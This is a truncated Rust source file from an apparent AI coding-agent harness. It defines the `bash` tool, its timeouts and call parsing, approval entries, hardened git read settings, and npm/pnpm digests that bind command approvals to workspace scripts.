//! The tool loop's parts (#298's integration): the `bash` tool, a call
//! assembled from its streamed fragments, the gate's judgement turned into
//! what runs, the allow set and the workspace store behind it, the `npm`
//! and `pnpm` digests, git's aliases and free reads, and the receipt.
//!
//! [`super::session`] runs the loop: a step is a request (#29 D11), and on a
//! call it asks [`Gate::judge`] what to do, runs what may run through the
//! session's [`Confinement`], and writes one `tool_call` line per call. This
//! module decides and builds; the session holds the lock, the clock and the
//! log.
//!
//! **What may run is [`super::shell_gate`]'s verdict**, read through
//! `judge_argv` on the argv the drive would run, `bash -c <command>`. This
//! module adds only what the module left to the integration (#298
//! 5983544366): an alias pre-expanded from git's own config before judging
//! ((f)), a free read run with git's configured programs off ((e)), and the
//! digests an `npm` approval binds to (point 6), and a `pnpm` one (#482).

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use crate::client::shape::{Message, ToolDefinition};
use crate::client::vocabulary;
use crate::digest::sha256_hex;
use crate::formats::log;
use crate::formats::record::json::{self, Value};
use crate::formats::regimen::{self, Regimen};
use crate::formats::shell::{self, Word};
use crate::isolation::{Confinement, Policy};

use super::output::OutputCap;
use super::shell_gate::{self, Approval, Denylist, Judgement, Scope, Segment, Shape, Verdict, Why};

/// The one tool the loop runs.
pub const BASH: &str = "bash";

levers! {
    /// The regimen key whose presence says the session runs commands: the
    /// pre-seeded session allow set, a list of command lines, empty for a
    /// session whose approval trace is the measurement (#29 5981447912; Q2's
    /// key).
    pub ALLOWED_COMMANDS = "allowed_commands";

    /// The regimen key for the approval lever's state: `"none"` turns
    /// approvals off -- every command runs with no gate decision and no prompt,
    /// under the regimen's isolation -- and needs no `allowed_commands`. Absent,
    /// the gate decides as it always has.
    pub APPROVAL = "approval";

    /// The regimen key for reading a tool call the model writes as text (#560):
    /// `"on"` recovers one, Qwen Code's way, when a turn makes no native call;
    /// `"off"`, the default, reads such a turn as an answer, as Pi and
    /// `OpenCode` 2 do (`docs/harness-baseline.md`).
    pub TOOL_CALL_TEXT_FALLBACK = "tool_call_text_fallback";

    /// The regimen's stance, a sentence carried into the receipt (#29
    /// 5981606817).
    pub APPROVAL_POLICY = "approval_policy";

    /// The table of limits on the tool loop. Its `max_steps` is the most steps
    /// one turn may take.
    pub LIMITS = "limits";

    /// The most steps one turn may take: at the top level, or inside
    /// [`LIMITS`].
    pub MAX_STEPS = "max_steps";

    /// The regimen key for the default timeout, in milliseconds (#613): a
    /// positive whole number, 0 for none, read leniently.
    pub BASH_TIMEOUT_MS = "bash_timeout_ms";

    /// The tools a session offers (#557): `bash` (the default), or `standard`,
    /// which adds read, write, edit, grep and glob.
    pub TOOL_SURFACE = "tool_surface";

    /// The table for the cap on tool output (#554): `cap = false` keeps each
    /// output whole, and `max_lines` and `max_bytes` set the limits.
    pub TOOL_OUTPUT = "tool_output";
}

/// What the receipt says of dependencies' lifecycle scripts: not gated
/// (#298 5981578399 point 6).
pub const LIFECYCLE_SCRIPTS: &str = "unguarded";

/// The config a free git read runs under: no fsmonitor hook, no pager, no
/// signature check (`gpg.program`), no external diff (#298 5983544366 (e);
/// review round 1, finding 2), no hook -- a read that refreshes the index
/// rewrites it and runs `post-index-change` (review round 3, finding 1).
/// Global options, so they come before the subcommand.
pub const GIT_FREE_CONFIG: &[&str] = &[
    "-c",
    "core.fsmonitor=",
    "-c",
    "core.pager=cat",
    "-c",
    "core.hooksPath=/dev/null",
    "-c",
    "log.showSignature=false",
    // An empty program, not "none": safe only with `--no-ext-diff`, which
    // every free read of `GIT_DIFFING` carries (round 3, finding 9).
    "-c",
    "diff.external=",
    "-c",
    "format.pretty=medium",
    "-c",
    "core.attributesFile=/dev/null",
    "-c",
    "diff.ignoreSubmodules=all",
];

/// The environment a free git read is run with, through `env`: a partial
/// clone's missing object is not fetched, which would run a transport --
/// `ssh` among them (measured on git 2.50.1: `log -p` in a blobless clone
/// fetches; with this set it refuses).
///
/// And no attributes but the repository's own `info/attributes`, which
/// [`Gate::judge`] requires empty: the tree's `.gitattributes` is read from
/// the empty tree (`GIT_ATTR_SOURCE`), the system's not at all, and
/// `core.attributesFile` is `/dev/null` -- so no attribute names a filter
/// or a diff driver for the repository's config to run (review round 2,
/// finding 1(a); measured on git 2.50.1).
pub const GIT_FREE_ENV: &[&str] = &[
    "GIT_NO_LAZY_FETCH=1",
    "GIT_ATTR_SOURCE=4b825dc642cb6eb9a060e54bf8d69288fbee4904",
    "GIT_ATTR_NOSYSTEM=1",
];

/// The diff options a free read of these subcommands runs with: no external
/// diff, no textconv. git reads them after the subcommand -- before it they
/// are `unknown option` -- and only these three take them.
pub const GIT_DIFFING: &[&str] = &["diff", "log", "show"];

/// See [`GIT_DIFFING`].
pub const GIT_NO_PROGRAMS: &[&str] = &["--no-ext-diff", "--no-textconv"];

/// The free reads that take `--ignore-submodules`, and the word they run
/// with: on the command line it beats a per-submodule `ignore` from
/// `.gitmodules` -- a tracked file -- or the config, which
/// `diff.ignoreSubmodules` does not (review round 3, finding 3; measured on
/// git 2.50.1). It goes right after the subcommand, not after the model's
/// words, where an option taking a value (`-S`) could swallow it; a later
/// submodule option of the model's own is never free
/// ([`shell_gate::git_is_free`]), so nothing after it overrides it.
pub const GIT_SUBMODULE_READS: &[&str] = &["status", "diff", "log", "show"];

/// See [`GIT_SUBMODULE_READS`].
pub const GIT_NO_SUBMODULES: &str = "--ignore-submodules=all";

/// The `npm` lifecycle scripts `npm install` and `npm ci` run from the
/// workspace's own `package.json`, whose text an install approval binds to:
/// npm 11.17.0's own `docs/content/using-npm/scripts.md` ("Life Cycle
/// Operation Order", `npm install` and `npm ci`), plus `dependencies`, which
/// it runs whenever `node_modules` changes.
pub const LIFECYCLE: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepublish",
    "preprepare",
    "prepare",
    "postprepare",
    "dependencies",
];

/// The `bash` tool's description (#558), by the harness vote: where Pi and
/// `OpenCode` 2 agree (a command run in the working directory), theirs;
/// where they differ, Qwen Code's; each sentence held to what this harness
/// does -- a fresh `bash -c` per call in the worktree, only the policy's
/// variables, no timeout, a call that returns when its leader exits (#551),
/// a confinement that may refuse -- and no rule it does not enforce.
pub const BASH_DESCRIPTION: &str = "Executes a bash command (as `bash -c <command>`) in the \
     working directory. Returns its standard output, then its standard error.\n\n\
     - Each call runs in a fresh shell that starts in the working directory: `cd` and exported \
     variables do not carry over to the next call, and only the environment variables the \
     session passes are set.\n\
     - There is no timeout. A command that does not exit on its own, such as a server or a \
     watcher, holds the call until the turn is cancelled: start it in the background with `&` \
     and redirect its output to a file.\n\
     - The call returns when the command exits. A process left running in the background keeps \
     running, but nothing it prints after the call returns is shown.\n\
     - The command may run in a sandbox: writes outside the working directory, some reads, and \
     network access can be refused.";

/// The `bash` tool's description where background commands are on
/// (#614): #558's, its advice to background with `&` replaced by the
/// harness's own background, Qwen Code's shape.
pub const BASH_DESCRIPTION_BACKGROUND: &str = "Executes a bash command (as `bash -c <command>`) \
     in the working directory. Returns its standard output, then its standard error.\n\n\
     - Each call runs in a fresh shell that starts in the working directory: `cd` and exported \
     variables do not carry over to the next call, and only the environment variables the \
     session passes are set.\n\
     - There is no timeout. A command that does not exit on its own, such as a server or a \
     watcher, holds the call until the turn is cancelled: run it with `is_background: true`.\n\
     - With `is_background: true` the call returns at once with the job's id, its output file \
     and its status file, and the command keeps running. To stop it, call the `task_stop` tool \
     with the job's id: it is a tool, not a shell command. When the job ends a notification \
     says so.\n\
     - The command may run in a sandbox: writes outside the working directory, some reads, and \
     network access can be refused.";

/// The default timeout when the regimen names none (#613): `OpenCode` 2's
/// and Qwen Code's 120000 ms, where Pi has none and so breaks no tie.
pub const DEFAULT_TIMEOUT_MS: u64 = 120_000;

/// The default timeout the regimen declares (#613): `None` for 0, else its
/// whole number of milliseconds, else [`DEFAULT_TIMEOUT_MS`].
#[must_use]
pub fn bash_timeout_ms(regimen: &Regimen) -> Option<u64> {
    match regimen.get(BASH_TIMEOUT_MS) {
        Some(regimen::Value::Integer(0)) => None,
        Some(regimen::Value::Integer(n)) if *n > 0 => Some(n.unsigned_abs()),
        _ => Some(DEFAULT_TIMEOUT_MS),
    }
}

/// What a call's own `timeout` says (#613, #931).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CallTimeout {
    /// None given: the session's default holds.
    Unset,
    /// 0: no timeout, as `OpenCode` 2's call
    /// (`oc:packages/core/src/tool/plugin/shell.ts:54-56` at `v2.0.32`) and
    /// Qwen Code's setting have it.
    Never,
    /// Its milliseconds.
    After(u64),
}

impl CallTimeout {
    /// The timeout the call runs under, `default` when it gave none.
    #[must_use]
    pub fn or(self, default: Option<u64>) -> Option<u64> {
        match self {
            Self::Unset => default,
            Self::Never => None,
            Self::After(ms) => Some(ms),
        }
    }
}

/// A call's own `timeout` (#613): none, 0 for no timeout, or its
/// milliseconds, with no upper bound: Pi
/// (`pi:packages/coding-agent/src/core/tools/bash.ts:40-43` at `v1.3.0`) and
/// `OpenCode` 2 (`oc:packages/core/src/tool/plugin/shell.ts:54-56` at
/// `v2.0.32`) agree on none (#931). Refused with Qwen Code's words
/// (`tools/shell.ts:5813-5826`) when it is not a whole number of
/// milliseconds, and when it is negative.
///
/// # Errors
///
/// The words the model is answered with.
pub fn timeout_of(arguments: &str) -> Result<CallTimeout, &'static str> {
    let Some(value) = serde_json::from_str::<serde_json::Value>(arguments)
        .ok()
        .and_then(|value| value.get("timeout").cloned())
    else {
        return Ok(CallTimeout::Unset);
    };
    let Some(ms) = value.as_i64().filter(|_| value.is_i64() || value.is_u64()) else {
        return Err("Timeout must be an integer number of milliseconds.");
    };
    match ms {
        0 => Ok(CallTimeout::Never),
        ms if ms < 0 => Err("Timeout must be 0 or a positive number."),
        ms => Ok(CallTimeout::After(ms.unsigned_abs())),
    }
}

/// `ms` in the words Qwen Code's description gives its default: `(2
/// minutes)`, or seconds, or nothing for an odd number.
fn in_words(ms: u64) -> String {
    let plural = |n: u64, unit: &str| format!(" ({n} {unit}{})", if n == 1 { "" } else { "s" });
    if ms.is_multiple_of(60_000) {
        plural(ms / 60_000, "minute")
    } else if ms.is_multiple_of(1000) {
        plural(ms / 1000, "second")
    } else {
        String::new()
    }
}

/// The `bash` tool's description once calls time out (#613): #558's, its
/// "no timeout" line replaced by Qwen Code's timeout sentence
/// (`tools/shell.ts:5684`), where Pi (seconds, no default) and `OpenCode`
/// 2 (milliseconds, 120000) differ; with background commands (#614), its
/// advice to background a longer command.
#[must_use]
pub fn bash_description(background: bool, timeout: Option<u64>) -> String {
    let timeout_line = match timeout {
        Some(ms) => format!(
            "- You can specify an optional timeout in milliseconds, 0 for none. If not \
             specified, commands will timeout after {ms}ms{}. A command at its timeout is \
             ended, and what it printed is returned.{}",
            in_words(ms),
            if background {
                " For longer commands, use `is_background: true` instead of a larger timeout."
            } else {
                ""
            }
        ),
        None => "- You can specify an optional timeout in milliseconds, 0 for none. If not \
                 specified, a command runs until it exits or the turn is cancelled."
            .to_owned(),
    };
    let running = if background {
        BACKGROUND_RUNNING
    } else {
        "- The call returns when the command exits. A process left running in the background \
         keeps running, but nothing it prints after the call returns is shown."
    };
    format!(
        "Executes a bash command (as `bash -c <command>`) in the working directory. Returns its \
         standard output, then its standard error.\n\n\
         - Each call runs in a fresh shell that starts in the working directory: `cd` and \
         exported variables do not carry over to the next call, and only the environment \
         variables the session passes are set.\n{timeout_line}\n{running}\n\
         - The command may run in a sandbox: writes outside the working directory, some reads, \
         and network access can be refused."
    )
}

/// The timed background `bash` line on a running job, in the maintainer's
/// words: it names `task_stop` as a tool, which the model had run as a shell
/// command.
pub const BACKGROUND_RUNNING: &str = "- With `is_background: true` the call returns at once with \
     the job's id, its output file and its status file, and the command keeps running, with no \
     timeout. To stop it, call the `task_stop` tool with the job's id: it is a tool, not a shell \
     command. When the job ends a notification says so.";

/// [`BACKGROUND_RUNNING`] as a log before it sent the line, so its heads
/// still rebuild (the digest decides).
pub const BACKGROUND_RUNNING_BEFORE_THE_TASK_STOP_TOOL: &str = "- With `is_background: true` the \
     call returns at once with the job's id, its output file and its status file, and the command \
     keeps running, with no timeout; `task_stop` stops it, and when it ends a notification says \
     so.";

/// `tools` with a timed background `bash`, if it is there, described as it
/// was before [`BACKGROUND_RUNNING`].
#[must_use]
pub fn with_bash_before_the_task_stop_tool(
    tools: &[ToolDefinition],
) -> Option<Vec<ToolDefinition>> {
    let at = tools.iter().position(|tool| {
        tool.name == BASH
            && tool
                .description
                .as_deref()
                .is_some_and(|text| text.contains(BACKGROUND_RUNNING))
    })?;
    let mut earlier = tools.to_vec();
    earlier[at].description = earlier[at].description.as_deref().map(|text| {
        text.replace(
            BACKGROUND_RUNNING,
            BACKGROUND_RUNNING_BEFORE_THE_TASK_STOP_TOOL,
        )
    });
    Some(earlier)
}

/// The `bash` tool once calls time out (#613): #614's, with `timeout`, no
/// upper bound and 0 for none (#931), and [`bash_description`].
#[must_use]
pub fn bash_tool_timed(background: bool, timeout: Option<u64>) -> ToolDefinition {
    let mut tool = bash_tool_with(background);
    tool.description = Some(bash_description(background, timeout));
    if let Value::Object(schema) = &mut tool.schema
        && let Some(Value::Object(properties)) = schema.get_mut("properties")
    {
        properties.insert(
            "timeout".to_owned(),
            Value::Object(BTreeMap::from([
                (
                    "description".to_owned(),
                    Value::String("Optional timeout in milliseconds, 0 for none".to_owned()),
                ),
                ("minimum".to_owned(), Value::Integer(0)),
                ("type".to_owned(), Value::String("integer".to_owned())),
            ])),
        );
    }
    tool
}

/// The `bash` tool's one argument's description (#558): Pi's and
/// `OpenCode` 2's, which agree.
pub const BASH_COMMAND_DESCRIPTION: &str = "Shell command to execute";

/// The `bash` tool as a request declares it: one string argument,
/// `command`, the shape I0 captured a real server calling, with its
/// description (#558).
#[must_use]
pub fn bash_tool() -> ToolDefinition {
    bash_tool_with(false)
}

/// The `bash` tool, with `is_background` (#614) when background commands
/// are on.
#[must_use]
pub fn bash_tool_with(background: bool) -> ToolDefinition {
    let text = |s: &str| Value::String(s.to_owned());
    let command = Value::Object(BTreeMap::from([
        ("description".to_owned(), text(BASH_COMMAND_DESCRIPTION)),
        ("type".to_owned(), text("string")),
    ]));
    let mut properties = BTreeMap::from([("command".to_owned(), command)]);
    if background {
        properties.insert(
            super::background::IS_BACKGROUND.to_owned(),
            Value::Object(BTreeMap::from([
                (
                    "description".to_owned(),
                    text(super::background::IS_BACKGROUND_DESCRIPTION),
                ),
                ("type".to_owned(), text("boolean")),
            ])),
        );
    }
    ToolDefinition {
        name: BASH.to_owned(),
        description: Some(
            if background {
                BASH_DESCRIPTION_BACKGROUND
            } else {
                BASH_DESCRIPTION
            }
            .to_owned(),
        ),
        schema: Value::Object(BTreeMap::from([
            ("properties".to_owned(), Value::Object(properties)),
            ("required".to_owned(), Value::Array(vec![text("command")])),
            ("type".to_owned(), text("object")),
        ])),
    }
}

/// The `bash` tool as it was declared before #558, the definition I0
/// captured: no description, and its argument's words from then. What a
/// log written before #558 sent, so its heads still rebuild.
#[must_use]
pub fn bash_tool_before_its_description() -> ToolDefinition {
    let text = |s: &str| Value::String(s.to_owned());
    let command = Value::Object(BTreeMap::from([
        ("description".to_owned(), text("the command to run in bash")),
        ("type".to_owned(), text("string")),
    ]));
    ToolDefinition {
        description: None,
        schema: Value::Object(BTreeMap::from([
            (
                "properties".to_owned(),
                Value::Object(BTreeMap::from([("command".to_owned(), command)])),
            ),
            ("required".to_owned(), Value::Array(vec![text("command")])),
            ("type".to_owned(), text("object")),
        ])),
        ..bash_tool()
    }
}

/// A call the model made, assembled from its fragments.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Call {
    /// Its index in the response.
    pub index: u64,
    /// Its id, as the first fragment carrying one said, or the one that the
    /// drive gave it ([`Calls::into_calls`]).
    pub id: String,
    /// The function's name, as the first fragment carrying one said. Empty if
    /// none did.
    pub name: String,
    /// The arguments text, every fragment in order.
    pub arguments: String,
}

/// A response's calls, built fragment by fragment.
#[derive(Debug, Default)]
pub struct Calls(BTreeMap<u64, Call>);

impl Calls {
    /// Add one fragment.
    pub fn piece(&mut self, index: u64, id: Option<&str>, name: Option<&str>, arguments: &str) {
        let call = self.0.entry(index).or_insert_with(|| Call {
            index,
            id: String::new(),
            name: String::new(),
            arguments: String::new(),
        });
        if call.id.is_empty()
            && let Some(id) = id
        {
            id.clone_into(&mut call.id);
        }
        if call.name.is_empty()
            && let Some(name) = name
        {
            name.clone_into(&mut call.name);
        }
        call.arguments.push_str(arguments);
    }

    /// Whether no fragment arrived.
    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.0.is_empty()
    }

    /// The calls of the answer to `request`, by index, each under an id that no
    /// call before it has, in `conversation` or in the answer. The server's own
    /// stands where it is one. A call that came with none, or with one that a
    /// call has already (#431), gets `drive-<request>-<index>`: a result says
    /// which call it answers by the id alone. What the server sent stays on the
    /// log's `delta` lines.
    #[must_use]
    pub fn into_calls(self, request: u64, conversation: &[Message]) -> Vec<Call> {
        let mut taken: BTreeSet<String> = conversation
            .iter()
            .flat_map(|message| &message.tool_calls)
            .map(|call| call.id.clone())
            .collect();
        let mut calls: Vec<Call> = self.0.into_values().collect();
        for call in &mut calls {
            if call.id.is_empty() || taken.contains(&call.id) {
                let given = format!("drive-{request}-{}", call.index);
                // The conversation may have come from another session, whose
                // requests were numbered from the start too.
                call.id = std::iter::once(given.clone())
                    .chain((2..=u32::MAX).map(|n| format!("{given}-{n}")))
                    .find(|id| !taken.contains(id))
                    .unwrap_or(given);
            }
            taken.insert(call.id.clone());
        }
        calls
    }
}

/// The command a `bash` call's arguments carry: exactly the object
/// `{"command": "<text>"}`, or nothing when they are not the JSON the tool
/// takes (refused `unparsable`).
#[must_use]
pub fn command_of(arguments: &str) -> Option<String> {
    let value: serde_json::Value = serde_json::from_str(arguments).ok()?;
    let object = value.as_object()?;
    // `command`, `is_background` (#614) when it is a boolean, and
    // `timeout` (#613), whose value `timeout_of` judges.
    let others = object
        .iter()
        .filter(|(key, _)| key.as_str() != "command" && key.as_str() != "timeout");
    for (key, value) in others {
        if key != super::background::IS_BACKGROUND || !value.is_boolean() {
            return None;
        }
    }
    object
        .get("command")
        .and_then(serde_json::Value::as_str)
        .map(str::to_owned)
}

/// Whether a `bash` call's arguments ask for the background (#614).
#[must_use]
pub fn background_of(arguments: &str) -> bool {
    serde_json::from_str::<serde_json::Value>(arguments)
        .ok()
        .and_then(|value| value.get(super::background::IS_BACKGROUND)?.as_bool())
        .unwrap_or(false)
}

/// The argv the drive runs a `bash` call's command as, and what its
/// `tool_call` line records as the model's own.
#[must_use]
pub fn argv_of(command: &str) -> Vec<String> {
    vec![BASH.to_owned(), "-c".to_owned(), command.to_owned()]
}

vocabulary! {
    /// Where an allow-set entry came from, as the receipt names it.
    Origin {
        /// The regimen's `allowed_commands`.
        Regimen => "regimen",
        /// The workspace store, decided in an earlier session.
        Store => "store",
        /// An operator's decision in this session.
        Operator => "operator",
    }
}

/// One standing approval in force: a shape, and for an `npm` script or
/// install the digest it binds to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    /// What it covers.
    pub shape: Shape,
    /// The sha256 an `npm run` or `npm install` approval binds to.
    pub digest: Option<String>,
    /// `session`, `workspace` or `preseeded`.
    pub scope: Scope,
    /// Where it came from.
    pub origin: Origin,
    /// When an operator decided it, on the log's clock; `None` for a
    /// pre-seed.
    pub decided_at: Option<u64>,
    /// Why the call it was decided for prompted; `None` for a pre-seed.
    pub why: Option<String>,
    /// When a workspace approval was kept, wall-clock milliseconds since
    /// the Unix epoch: the store's `approved_unix_ms`. `None` for any other.
    pub approved_unix_ms: Option<u64>,
}

/// The log's word for a scope.
#[must_use]
pub fn scope_tag(scope: Scope) -> log::ApprovalScope {
    match scope {
        Scope::Once => log::ApprovalScope::Once,
        Scope::Session => log::ApprovalScope::Session,
        Scope::Workspace => log::ApprovalScope::Workspace,
        Scope::Preseeded => log::ApprovalScope::Preseeded,
    }
}

/// The `why` word for a prompting segment: the gate module's own three.
#[must_use]
pub fn why_word(why: &Why) -> &'static str {
    match why {
        Why::Unparsable(_) => "unparsable",
        Why::Dynamic(_) => "dynamic",
        Why::NotApproved => "not_approved",
    }
}

/// What a standing `npm` or `pnpm` approval binds to, by its shape. A shape
/// that is neither is a package-manager command no standing approval
/// covers.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Bound {
    /// `npm run <x>`, `npm test` and the like: the text of the scripts npm
    /// runs for it.
    Script,
    /// `npm install` or `npm ci`: the workspace's own lifecycle scripts.
    Lifecycle,
}

/// The one spelling of `run` a standing approval covers (review round 2,
/// finding 2: an alias or an abbreviation -- `run-s`, `rum` -- prompts every
/// time, `once` still answering it). pnpm's is the same word.
const NPM_RUN: &str = "run";

/// npm's commands that run a script of their own name, each by its one
/// spelling, and the scripts it runs. `restart` runs `restart` if there is
/// one and `stop` then `start` if not, so it binds to all three. pnpm's are
/// the same words over the same scripts (pnpm 11.21.0, measured: `pnpm
/// restart` runs `stop`, `restart` and `start`, each with its `pre` and
/// `post`; `pnpm stop` runs `scripts.stop`).
const NPM_NAMED: &[(&str, &[&str])] = &[
    ("test", &["test"]),
    ("start", &["start"]),
    ("stop", &["stop"]),
    ("restart", &["restart", "stop", "start"]),
];

/// What an install subcommand may carry under a standing approval.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Carries {
    /// Nothing: the bare command.
    Nothing,
    /// Nothing, or plain package names ([`plain_package`]).
    PlainPackages,
}

/// The `pnpm` lifecycle scripts `pnpm install` runs from the workspace's
/// own `package.json`: pnpm 11.21.0's `dist/pnpm.mjs`, `DEV_PREINSTALL`
/// (`pnpm:devPreinstall`, run before any dependency is installed) and the
/// importer stages `runLifecycleHooksConcurrently` runs.
pub const PNPM_LIFECYCLE: &[&str] = &[
    "pnpm:devPreinstall",
    "preinstall",
    "install",
    "postinstall",
    "preprepare",
    "prepare",
    "postprepare",
];

/// A package manager whose standing approvals bind to digests (#482): the
/// words and files in which pnpm differs from npm. Everything else -- `run`
/// and [`NPM_NAMED`], the program exactly as written, no option word, no
/// environment prefix, a `package.json` read or failed closed -- is one code
/// path for both.
#[derive(Debug)]
struct Manager {
    /// The program, exactly: never a path to one.
    program: &'static str,
    /// The install subcommands a standing approval covers, each by its one
    /// spelling, and what it may carry.
    installs: &'static [(&'static str, Carries)],
    /// The workspace's own scripts an install runs.
    lifecycle: &'static [&'static str],
    /// The files, beyond [`npm_files`], that every digest holds: what the
    /// manager reads as configuration or runs as code in the worktree.
    files: &'static [&'static str],
    /// The `package.json` fields every digest holds, beside the scripts.
    fields: &'static [&'static str],
    /// Whether a script it runs may install first: then a script's digest
    /// also holds what the install runs.
    installs_before_run: bool,
    /// The manifests it reads in place of an absent `package.json`, which
    /// no digest reads: while one is there, none of its commands is standing.
    manifests: &'static [&'static str],
    /// The config files searched for [`Manager::unbound`].
    config: &'static [&'static str],
    /// Words that, in a [`Manager::config`] file or a [`Manager::fields`]
    /// value, name code it loads that no digest holds: while one is there,
    /// none of its commands is standing. Lower-case, matched in any case.
    unbound: &'static [&'static str],
}

/// npm: `install` bare or with plain package names, `ci` bare.
const NPM: Manager = Manager {
    program: "npm",
    installs: &[
        ("install", Carries::PlainPackages),
        ("ci", Carries::Nothing),
    ],
    lifecycle: LIFECYCLE,
    files: &[],
    fields: &[],
    installs_before_run: false,
    manifests: &[],
    config: &[],
    unbound: &[],
};

/// pnpm 11.21.0: `install` and `i` bare (pnpm adds a package with `add`),
/// its manifest `package.json`, else `package.json5`, else `package.yaml`
/// (`MANIFEST_BASE_NAMES`); a pnpmfile a setting names (`pnpmfile`,
/// `globalPnpmfile`) or a `configDependencies` plugin brings is loaded for
/// every command (`installConfigDepsAndLoadHooks`), and is in no digest
/// (#484's review round 1, findings 1 and 2: fail closed).
///
/// `add` with plain package names. A hook in `.pnpmfile.mjs`, or else
/// `.pnpmfile.cjs`, runs JS; `pnpm-workspace.yaml` holds pnpm's settings
/// (`allowBuilds`, `onlyBuiltDependencies`, `scriptShell`,
/// `verifyDepsBeforeRun`, …); `package.json`'s `packageManager` and
/// `devEngines` pick the pnpm that runs (it downloads and switches), and
/// its `pnpm` field holds settings. `verifyDepsBeforeRun` defaults to
/// `install`, so a script may install first.
const PNPM: Manager = Manager {
    program: "pnpm",
    installs: &[
        ("install", Carries::Nothing),
        ("i", Carries::Nothing),
        ("add", Carries::PlainPackages),
    ],
    lifecycle: PNPM_LIFECYCLE,
    files: &[".pnpmfile.cjs", ".pnpmfile.mjs", "pnpm-workspace.yaml"],
    fields: &["packageManager", "devEngines", "pnpm"],
    installs_before_run: true,
    manifests: &["package.json5", "package.yaml"],
    config: &["pnpm-workspace.yaml", ".npmrc"],
    unbound: &["pnpmfile", "configdependencies"],
};

/// The package managers whose approvals bind to digests.
const MANAGERS: &[Manager] = &[NPM, PNPM];

/// Other names a manager answers to, which no standing approval covers:
/// `pn`, pnpm 11.21.0's alias of `pnpm`.
const MANAGER_ALIASES: &[&str] = &["pn"];

/// The manager a shape's program names: the program, or a pnpm a runner
/// pinned (`pnpm@11.20.0`, [`shell_gate::package_of`]).
fn manager(program: &str) -> Option<&'static Manager> {
    let program = shell_gate::package_of(program);
    MANAGERS.iter().find(|manager| manager.program == program)
}

/// A simple command's manager and its words from the program on: the
/// program exactly as written, or a pnpm run through a runner that can be
/// shaped as its own ([`shell_gate::through`], #484's ruling).
fn manager_words(words: &[Word]) -> Option<(&'static Manager, &[Word])> {
    // `npm exec pnpm …` is pnpm's, not npm's.
    if let Some(through) = shell_gate::through(words) {
        return Some((manager(through.package)?, through.words)).filter(|_| through.plain);
    }
    let first = words.first().filter(|w| w.literal)?;
    let manager = MANAGERS.iter().find(|m| m.program == first.text)?;
    Some((manager, words))
}

/// Whether `program` is a package manager: then a command of it that is
/// not [`Bound`] is covered by no standing approval.
fn manages(program: &str) -> bool {
    manager(program).is_some() || MANAGER_ALIASES.contains(&program)
}

fn bound(shape: &Shape) -> Option<Bound> {
    let manager = manager(&shape.program)?;
    let subcommand = shape.subcommand.as_deref()?;
    if subcommand == NPM_RUN || NPM_NAMED.iter().any(|(name, _)| *name == subcommand) {
        Some(Bound::Script)
    } else if manager.installs.iter().any(|(name, _)| *name == subcommand) {
        Some(Bound::Lifecycle)
    } else {
        None
    }
}

/// The worktree's `package.json`, read: the whole value and its `scripts`
/// table.
struct Package {
    whole: serde_json::Value,
    scripts: serde_json::Map<String, serde_json::Value>,
}

/// `package.json` in `worktree`: empty when there is none, `scripts` empty
/// when it has none; `None` when there is one this cannot read -- npm reads
/// a byte-order mark or a lone surrogate escape that `serde_json` refuses,
/// and every script would read as absent -- so no digest can be named and no
/// npm command is standing (review round 3, finding 7).
fn package_json(worktree: &Path) -> Option<Package> {
    let bytes = match std::fs::read(worktree.join("package.json")) {
        Ok(bytes) => bytes,
        Err(why) if why.kind() == std::io::ErrorKind::NotFound => {
            return Some(Package {
                whole: serde_json::Value::Null,
                scripts: serde_json::Map::new(),
            });
        }
        Err(_) => return None,
    };
    let whole: serde_json::Value = serde_json::from_slice(&bytes).ok()?;
    let scripts = match whole.get("scripts") {
        None => serde_json::Map::new(),
        Some(scripts) => scripts.as_object()?.clone(),
    };
    Some(Package { whole, scripts })
}

/// The script npm runs in place of an absent `start`, and the file it
/// runs: `node server.js` when `server.js` exists (npm 11.17.0's
/// `docs/content/commands/npm-start.md`; pnpm 11.21.0 the same, measured).
/// A `start` or `restart` digest holds that file's bytes (review round 3,
/// finding 5).
const NPM_DEFAULT_START: (&str, &str) = ("start", "server.js");

/// `name`'s line in a digest: its sha256 in `worktree`, or `absent`.
fn file_line(text: &mut String, worktree: &Path, name: &str) {
    let digest = std::fs::read(worktree.join(name))
        .map_or_else(|_| "absent".to_owned(), |bytes| sha256_hex(&bytes));
    let _ = writeln!(text, "{name} {digest}");
}

/// The lines every npm digest opens with: the sha256 of each file in the
/// worktree that changes what npm runs without being a script -- `.npmrc`
/// (`script-shell`, `node-options`, …) and `binding.gyp` (an install's
/// default `node-gyp rebuild`) -- or `absent` (review round 2, finding 2).
fn npm_files(worktree: &Path) -> String {
    let mut text = String::new();
    for name in [".npmrc", "binding.gyp"] {
        file_line(&mut text, worktree, name);
    }
    text
}

/// The worktree's `package.json` as `manager` reads it: `None` when it
/// cannot be read ([`package_json`]), when `package.json` is absent and one
/// of the manager's other [`Manager::manifests`] is there, or when a
/// [`Manager::config`] file or a [`Manager::fields`] value mentions an
/// [`Manager::unbound`] word -- or a config file cannot be read.
fn manager_package(manager: &Manager, worktree: &Path) -> Option<Package> {
    let package = package_json(worktree)?;
    let absent = |name: &str| {
        std::fs::symlink_metadata(worktree.join(name))
            .is_err_and(|why| why.kind() == std::io::ErrorKind::NotFound)
    };
    if absent("package.json") && manager.manifests.iter().any(|name| !absent(name)) {
        return None;
    }
    let mentions = |text: &str| {
        let text = text.to_ascii_lowercase();
        manager.unbound.iter().any(|word| text.contains(word))
    };
    for name in manager.config {
        match std::fs::read(worktree.join(name)) {
            Ok(bytes) if mentions(&String::from_utf8_lossy(&bytes)) => return None,
            Err(why) if why.kind() != std::io::ErrorKind::NotFound => return None,
            _ => {}
        }
    }
    let unbound_field = manager.fields.iter().any(|field| {
        package
            .whole
            .get(*field)
            .is_some_and(|value| mentions(&value.to_string()))
    });
    (!unbound_field).then_some(package)
}

/// The lines every digest of `manager` opens with: [`npm_files`] (pnpm
/// reads `.npmrc` too), then its own [`Manager::files`], then its
/// [`Manager::fields`], each `name=json` or `name` alone where absent.
fn manager_files(manager: &Manager, worktree: &Path, package: &Package) -> String {
    let mut text = npm_files(worktree);
    for name in manager.files {
